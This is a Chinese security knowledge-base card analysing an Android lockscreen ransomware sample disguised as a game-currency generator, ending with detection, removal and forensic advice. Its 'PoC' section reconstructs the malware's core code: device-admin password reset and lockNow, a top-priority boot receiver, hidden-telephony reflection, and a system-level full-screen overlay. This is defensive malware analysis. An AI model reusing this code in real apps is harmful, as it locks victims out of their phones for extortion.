---
id: mobile-android-device-admin-lockscreen-overlay-call-unlock
title: Android 设备管理器锁屏病毒：MyAdmin 在 onEnabled/onPasswordChanged/onDisableRequested 里 resetPassword+lockNow 强制锁屏，BOOT_COMPLETED（priority 2147483647）拉起 Service 加 type=2010 全屏悬浮窗，来电号码与 res/raw 解密值匹配后经 ITelephony 反射挂断解锁
type: scenario
domain: mobile
path: mobile/android
technique: android-device-admin-lockscreen-overlay-call-unlock
tags:
- android
- malware
- device-admin
- ransomware
- lockscreen
- overlay
- windowmanager
- boot-completed
- telephony
- smali
- apk
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1340
  verified_at: '2026-12-17T01:47:32+08:00'
  notes: V1340 已对照原文全文（47266 字）与 4 张图核对：01 设备管理器激活页（王者荣耀点卷生成器/Erase all data/Change screen-unlock password/Set password rules）、02 res/raw 四文件（pin.txt 13B、hm.txt 25B、gdmm.txt 174B、bahk.txt 21B）、03 扫码找我解锁二维码、04 Service 生命周期图；Manifest 四大组件、M.activiteDevice、MyAdmin onEnabled/onPasswordChanged/onDisableRequested、bbb.onReceive（priority 2147483647、abortBroadcast、startService）、s.onCreate（ADRTLogCatReader.onContext、注册 PHONE_STATE/SMS_RECEIVED、反射 getITelephony、DU 初始化、vibrate{long[]{100,1500,100,1500},0}）、s.c()（type=2010/format=1/flags=0x500/gravity=49/w=h=-1、inflate 0x7F030001、4 个 TextView 0x7F0A0000-0003、Lycorisradiata+三段 hex 经 DU.getbah/decrypt、raw 0x7F060000 经 BAH.getString/DU.getsss）、MD5Util.getMD5String 大写 hex 与作者标记、来电解锁行为均与原文一致；卡片已注明 IncomingCallReceiver/DU/BAH 完整 smali 原文未给出。dedup_review 复核：new（top related 为短信拦截型设备管理器木马卡，不同恶意家族/目标），成立。原文无受影响版本（样本分析），未设置。未执行样本。
url: /docs/mobile/android/mobile-android-device-admin-lockscreen-overlay-call-unlock/
draft: false
kb_aliases:
- Android 锁屏病毒
- 设备管理器锁屏勒索
- resetPassword lockNow 锁屏
- 全屏悬浮窗锁屏
- 来电号码解锁
- type 2010 悬浮窗
- 来电解锁锁屏
---

## 一句话结论

一款 Android 锁屏病毒（样本名“红包强盗(后台版)”/manifest label“王者荣耀点卷生成器”，包名 `com.cjk`）先引导用户激活自己为设备管理员：`MyAdmin`（DeviceAdminReceiver）在 `onEnabled` 里用 `DevicePolicyManager.resetPassword(pwd, 0)` 改掉锁屏密码，在 `onPasswordChanged`/`onDisableRequested` 里 `lockNow()`+`resetPassword(pwd, 0)` 改密码/尝试取消管理员就再锁；`bbb` 接收器以 `priority=2147483647` 监听 `BOOT_COMPLETED` 并 `abortBroadcast()` 后拉起 Service `s`，`s.c()` 用 `WindowManager.addView` 加 `type=2010`（系统级）、`flags=0x500`、宽高 MATCH_PARENT 的全屏悬浮窗锁屏并循环震动；解锁靠来电广播把来电号码与 `res/raw` 解密出的号码比对，匹配才挂断电话、移除锁屏布局、静音并停服务。

## 原理

- **清单与组件**：`activity .M`（MAIN/LAUNCHER）、`service s`、`receiver bbb`（只挂 `android.intent.action.BOOT_COMPLETED`，`android:priority="2147483647"`）、`receiver .MyAdmin`（`meta-data android.app.device_admin=@xml/my_admin` + `android.app.action.DEVICE_ADMIN_ENABLED`）。无 so、未加壳。
- **激活引导**：`M.activiteDevice()` 构造 `Intent("android.app.action.ADD_DEVICE_ADMIN")`，`putExtra("android.app.extra.DEVICE_ADMIN", new ComponentName(this, Class.forName("com.cjk.MyAdmin")))` 后 `startActivityForResult(intent, 0)`，弹系统设备管理器激活页（模拟器截图即“Activate device administrator? … Erase all data / Change the screen-unlock password / Set password rules”）。
- **锁屏核心（MyAdmin extends DeviceAdminReceiver）**：密码来自 `DU.getsss(BAH.getString(res.openRawResource(0x7f060002)).replace("\n",""))`（读 res/raw 加密文本并解码）。
  - `onEnabled`：`startService(Class.forName("com.cjk.s"))` 后 `getManager(context).resetPassword(passwd, 0)`——激活管理员即把锁屏密码改成攻击者的密码。
  - `onPasswordChanged`：`getManager(ctx).lockNow(); getManager(ctx).resetPassword(v7, 0);`——用户改密码立刻重新锁屏并改回。
  - `onDisableRequested`：同样 `lockNow(); resetPassword(v7, 0);`——尝试取消设备管理员时再锁一次（抗解除）。
- **开机自启**：`bbb.onReceive` 判 `action == BOOT_COMPLETED` 时 `abortBroadcast()` 截断同广播，再 `startService(new Intent(context, Class.forName("com.cjk.s")).addFlags(0x10000000))`（`FLAG_ACTIVITY_NEW_TASK`）拉起锁屏服务。
- **Service `s` 的 onCreate**：`ADRTLogCatReader.onContext(this, "com.aide.ui")`（AIDE 调试类：仅 `ApplicationInfo.flags & 2` 可调试时启线程跑 `logcat -v threadtime` 并广播日志到 `com.aide.ui`，说明样本用 AIDE 开发，非恶意逻辑）；`registerReceiver(new s$IncomingCallReceiver(this), filter)`（filter 加 `android.intent.action.PHONE_STATE` 与 `android.provider.Telephony.SMS_RECEIVED`）；取 `audio`/`phone` 系统服务；反射隐藏 API 拿 ITelephony：`Class.forName("android.telephony.TelephonyManager").getDeclaredMethod("getITelephony", null)` → `setAccessible(true)` → `invoke(telephonyManager)` 得 `ITelephony` 存 `iTelephony`（解锁时挂断通信用）；`des = new DU(new DU("bah.java").decrypt("8e6762e8737463a957dc390bff4eb8e8"))` 初始化 DES 加解密对象；`getSharedPreferences(bahk, 0).edit()`；`Vibrator.vibrate(new long[]{100,1500,100,1500}, 0)` 循环震动（每 0.1s 震 1.5s）。
- **全屏锁屏悬浮窗（`s.c()`，onStart 调用）**：`WindowManager.LayoutParams` 置 `type=2010`（系统级窗口 TYPE_SYSTEM_ERROR）、`format=1`、`flags=0x500`（FLAG_LAYOUT_IN_SCREEN|FLAG_FULLSCREEN）、`gravity=49`、`x=y=0`、`width=height=-1`（MATCH_PARENT）；`LayoutInflater.from(getApplication()).inflate(0x7F030001, null)`（layout/newone.xml）后 `mWindowManager.addView(mFloatLayout, wmParams)` 全屏盖住桌面；再 `findViewById` 拿 4 个 TextView（`0x7F0A0000` wb、`0x7F0A0001` bah、`0x7F0A0002` cjk、`0x7F0A0003` tv），文本由 `Lycorisradiata + 三段长 hex 密文` 拼串后 `DU.getbah(...)` → `des.decrypt(...)` 解密并 append；另有 `openRawResource(0x7F060000)` → `BAH.getString(...)` → 去换行 → `DU.getsss(...)` 填到 cjk。
- **加密资源**：`res/raw` 下 4 个可疑文本 `pin.txt`(13B)、`hm.txt`(25B)、`gdmm.txt`(174B)、`bahk.txt`(21B)，内容是 `Cj09QU80TVRu`、`Cj1rRE0xY3puMllqTTVuVE0=` 这类 base64 观感串；`res/drawable` 里还有“扫码找我解锁”的 QQ 二维码。字符串经过 `BAH.getString`（自定义解码）+ `DU`（DES 加解密，`decrypt`/`getbah`/`getsss`）两层还原，用于密码、提示语、解锁号码等。
- **作者标记与 MD5 派生**：`s.<init>` 里 `bahk="by:彼岸花 qq:127****738"`（同时作 SharedPreferences 名），`Lycorisradiata = MD5Util.getMD5String(bahk)`——`getMD5String` 对字符串 `getBytes()` 做 MD5 `digest()`，再按 `charArray1={'0'..'9','A'..'F'}` 把每个字节拆成高 4 位、低 4 位两个字符拼成 32 位大写 hex（就是标准大写 MD5 hex），并作为上面各密文前缀参与解密。
- **来电解锁**：`IncomingCallReceiver` 在收到电话时取来电号码，与 `hm` 资源解密出的字符串比较：相等则结束前台呼叫（`iTelephony.endCall()`）、移除 `newone` 锁屏布局（removeView）、把铃声设为静音、`stopService(s)`——即解锁；不相等则拦截这条广播，维持锁屏。
- **整体闭环**：设备管理器防卸载/改密码（`resetPassword`+`lockNow`）+ 最高优先级 BOOT_COMPLETED 自启（`abortBroadcast`）+ 系统级全屏悬浮窗（type 2010）+ 循环震动 = 开机即锁；解锁只有“拨打约定号码”或扫码联系作者两条路。

## 触发条件

- 用户安装并打开该 APK，在系统弹窗中同意激活设备管理器（授予设备管理员权限，Android 6+ 还需在弹窗点 Activate）。
- 设备授予其 `READ_PHONE_STATE`/短信等权限并被拉起（开机广播 `BOOT_COMPLETED`，receiver priority 取 int 最大值可抢在系统/其它应用前并 `abortBroadcast()`）。
- 系统允许 `type=2010` 的系统窗口（旧 Android / 已授 `SYSTEM_ALERT_WINDOW` 等）；样本按旧版 Android（模拟器）行为编写。
- 解锁需要：用另一部电话拨打受害者手机（来电号码等于 `hm` 解密值，且应用已获电话状态权限）触发 `IncomingCallReceiver`；或按二维码联系作者。

## 利用步骤

1. `aapt dump xmltree`/反编译看 `AndroidManifest.xml` 四大组件：重点 `service s`、`receiver bbb`（BOOT_COMPLETED、priority 2147483647）、`receiver .MyAdmin`（device_admin meta-data），以及 `activity .M` 的 `activiteDevice()`。
2. 模拟器安装后直接看行为：弹设备管理器激活页（截图），激活后出现锁屏悬浮窗并持续震动。
3. 解包看 `res/raw`（pin/hm/gdmm/bahk 四个 txt 密文）与 `res/drawable`（“扫码找我解锁”二维码），确认无 so、未加固。
4. 读 smali：`s.<init>`/`s.onCreate`/`s.c`（反射 getITelephony、注册电话/短信广播、vibrator、WindowManager type=2010 悬浮窗、4 个 TextView 解密填充）、`MyAdmin`（resetPassword/lockNow）、`bbb.onReceive`（abortBroadcast+startService）、`M.activiteDevice`（ADD_DEVICE_ADMIN）。
5. 还原算法：`MD5Util.getMD5String` 把任意串转大写 MD5 hex（`Lycorisradiata`）；`DU.getbah`/`DU.decrypt`（DES）与 `BAH.getString` 解开 res/raw 密文，得到锁屏密码/提示/解锁号码。
6. 梳理解锁路径与 IOC（包名 com.cjk、MD5 F3ADAADC7A8CB0D16A1AD05AADC8B1F2、作者标记字符串），供查杀与应急。

## PoC

```java
// ① MyAdmin extends DeviceAdminReceiver：激活/改密/尝试取消管理员时都锁屏
String pwd = DU.getsss(BAH.getString(res.openRawResource(0x7f060002)).replace("\n", ""));
dpm.resetPassword(pwd, 0);                       // onEnabled
dpm.lockNow(); dpm.resetPassword(pwd, 0);        // onPasswordChanged / onDisableRequested

// ② bbb.onReceive：最高优先级开机广播 → 截断广播并拉起锁屏服务
if (intent.getAction().equals("android.intent.action.BOOT_COMPLETED")) {
    abortBroadcast();
    startService(new Intent(ctx, Class.forName("com.cjk.s")).addFlags(0x10000000));
}

// ③ s.onCreate：反射隐藏 API 取 ITelephony（解锁时 endCall）
Method m = Class.forName("android.telephony.TelephonyManager")
        .getDeclaredMethod("getITelephony", (Class[]) null);
m.setAccessible(true);
ITelephony itel = (ITelephony) m.invoke(getSystemService("phone"));

// ④ s.c()：type=2010 系统级全屏悬浮窗
WindowManager.LayoutParams p = new WindowManager.LayoutParams();
p.type = 2010; p.flags = 0x500; p.gravity = 49; p.width = -1; p.height = -1; p.format = 1;
wm.addView(LayoutInflater.from(getApplication()).inflate(0x7F030001, null), p);
```

```text
# 分析/还原路径：
#   AndroidManifest（四大组件）→ 模拟器验证（设备管理器页 + 锁屏）
#   → res/raw 密文（pin.txt / hm.txt / gdmm.txt / bahk.txt）
#   → smali：s.<init>/onCreate/c、MyAdmin(onEnabled/onPasswordChanged/onDisableRequested)、bbb、M.activiteDevice
#   → MD5Util.getMD5String（大写 MD5 hex） + BAH.getString + DU(DES) 解出密码与解锁号码
#   → 来电号码 == hm 解密值：iTelephony.endCall() + removeView + 静音 + stopService（解锁）
```

说明：仅用于恶意样本分析与授权测试；文中未给出 `DU`/`BAH`/`IncomingCallReceiver` 的完整 smali，解密算法（DES 密钥/自定义 base64 表）与具体号码需按样本补充分析，本卡按原文正文撰写。

## 变体与关联

- 变体：同类锁屏勒索还会用 `resetPassword` 的 `DevicePolicyManager` 其他策略（`setMaximumFailedPasswordsForWipe`、`wipeData`、锁屏相机禁用）、`TYPE_SYSTEM_ERROR`/`TYPE_APPLICATION_OVERLAY` 悬浮窗或 `BLOCK_SCREEN`/无障碍遮罩；解锁条件可改为短信口令、时间、付费；`abortBroadcast` 在 Android 4.4+ 对有序广播才有效，高版本可能需 `priority` 与其它手法配合。
- 关联：[[mobile-android-sms-interceptor-device-admin-hide-observer-sms-command]]（同用 DeviceAdminReceiver 做设备管理器抗卸载，但那款是短信拦截木马——不同恶意家族与不同目标，本卡是锁屏勒索+来电号码解锁）；[[mobile-android-remote-assistance-apk-accessibility-mediaprojection-webrtc]]（另一种 high 权限 APK 保活/悬浮窗组合，不同场景）。
- 边界：需用户手动同意激活设备管理器（无法静默）；`getITelephony` 反射在高版本 Android 受限；`type=2010` 悬浮窗在 Android 8+ 需相应权限/被限制；原文的 smali 分析覆盖 `s`、MyAdmin、bbb、M，`IncomingCallReceiver` 与 `DU`/`BAH` 仅正文概述。

## 检测与防御

- 检测：`AndroidManifest` 中出现 `BIND_DEVICE_ADMIN` + `DEVICE_ADMIN_ENABLED` + 高优先级 `BOOT_COMPLETED`（priority 2147483647）组合；代码中 `DevicePolicyManager.resetPassword/lockNow`、`WindowManager.LayoutParams.type=2010`、反射 `getITelephony`、`Vibrator.vibrate(long[],0)` 循环、`res/raw` 里 base64 观感文本。
- 防御：不安装来源不明的“点卷生成器/红包”类 APK；不随意激活设备管理员；已激活的可先进入安全模式/ADB `adb shell dpm remove-active-admin` 卸载，或线刷恢复；企业 MDM 限制设备管理员白名单；Android 高版本收紧设备管理员 API（resetPassword 废弃、悬浮窗需权限）。
- 取证：`settings get global device_provisioned` / `dumpsys device_policy`，查设备管理员列表、包名 com.cjk、MD5 F3ADAADC7A8CB0D16A1AD05AADC8B1F2 及作者标记字符串。
